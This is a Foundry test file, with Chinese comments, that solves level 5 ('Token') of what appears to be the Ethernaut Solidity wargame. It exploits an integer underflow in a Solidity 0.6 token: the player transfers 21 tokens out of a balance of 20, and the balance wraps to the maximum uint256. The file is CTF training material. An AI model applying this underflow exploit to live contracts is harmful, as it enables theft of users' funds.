// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {Test} from "forge-std/Test.sol";

// 0.6 合约 → 只声明接口，用字节码部署（同 Level 2 技巧）
interface IToken {
    function transfer(address _to, uint256 _value) external returns (bool);
    function balanceOf(address) external view returns (uint256);
}

interface ITokenFactory {
    function createInstance(address _player) external payable returns (address);
    function validateInstance(address payable _instance, address _player) external view returns (bool);
}

// Level 5: Token
// Solidity 0.6 无溢出检查：20 - 21 下溢成 2^256 - 1，require(余额-金额 >= 0) 形同虚设
// 历史原型：2018 年 BeautyChain (BEC) 下溢砸盘事件
contract Level05_Token_Test is Test {
    address public player = makeAddr("player");
    ITokenFactory public factory;
    IToken public token;

    function setUp() public {
        bytes memory code = vm.getCode("src/levels/TokenFactory.sol:TokenFactory");
        address addr;
        assembly {
            addr := create(0, add(code, 0x20), mload(code))
        }
        require(addr != address(0), "deploy factory failed");
        factory = ITokenFactory(addr);
        token = IToken(factory.createInstance(player));
        assertEq(token.balanceOf(player), 20, "player should start with 20 tokens");
    }

    function test_Solve() public {
        // 只有 20 个币，却转走 21 个 → 下溢 → 余额变成 2^256 - 1
        vm.prank(player);
        token.transfer(address(0xdead), 21);

        // 余额 = 天文数字，远大于 20
        assertEq(token.balanceOf(player), type(uint256).max, "underflow should give max balance");
        assertTrue(
            factory.validateInstance(payable(address(token)), player),
            "level 5 not cleared"
        );
    }
}
